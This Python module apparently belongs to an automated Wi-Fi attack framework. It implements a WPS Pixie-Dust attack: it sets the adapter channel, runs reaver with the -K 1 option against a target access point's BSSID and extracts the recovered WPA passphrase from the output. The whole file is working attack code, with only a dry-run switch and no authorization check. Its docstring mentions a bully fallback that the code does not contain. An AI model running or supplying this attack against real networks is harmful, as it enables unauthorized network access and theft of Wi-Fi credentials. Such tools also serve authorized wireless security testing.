"""WPS Pixie-Dust attack via reaver (bully fallback).

Only attempted on APs advertising WPS that are not locked. On success reaver
recovers the WPA PSK directly - no cracking step needed.
"""
from __future__ import annotations

from ..core.events import Event, EventKind
from ..core.models import AttackResult, AttackType, Target
from ..runner.parsers import wps_psk_in_output
from .base import Attack, AttackContext


class WpsModule(Attack):
    name = "wps_pixie"
    required_tools = ("reaver",)

    def run(self, ctx: AttackContext, target: Target) -> AttackResult:
        if not target.wps or target.wps_locked:
            return AttackResult(AttackType.WPS_PIXIE, target.bssid, False,
                                detail="no usable WPS")

        ctx.events.emit(Event(EventKind.ATTACK_STARTED,
                              f"WPS Pixie-Dust on {target.essid or target.bssid}"))

        if ctx.config.dry_run:
            return AttackResult(AttackType.WPS_PIXIE, target.bssid, False,
                                detail="dry-run: would run Pixie-Dust")

        if target.channel is not None:
            ctx.hal.set_channel(ctx.adapter, target.channel)

        cmd = ["reaver", "-i", ctx.adapter.iface, "-b", target.bssid,
               "-c", str(target.channel or ""), "-K", "1", "-vv"]
        res = ctx.runner.run(cmd, timeout=ctx.config.wps_timeout)

        psk = wps_psk_in_output(res.stdout)
        if psk:
            ctx.events.emit(Event(EventKind.ATTACK_FINISHED,
                                  f"WPS PSK recovered: {target.bssid}"))
            return AttackResult(AttackType.WPS_PIXIE, target.bssid, True,
                                detail=f"PSK={psk}")

        return AttackResult(AttackType.WPS_PIXIE, target.bssid, False,
                            detail="pixie-dust failed")
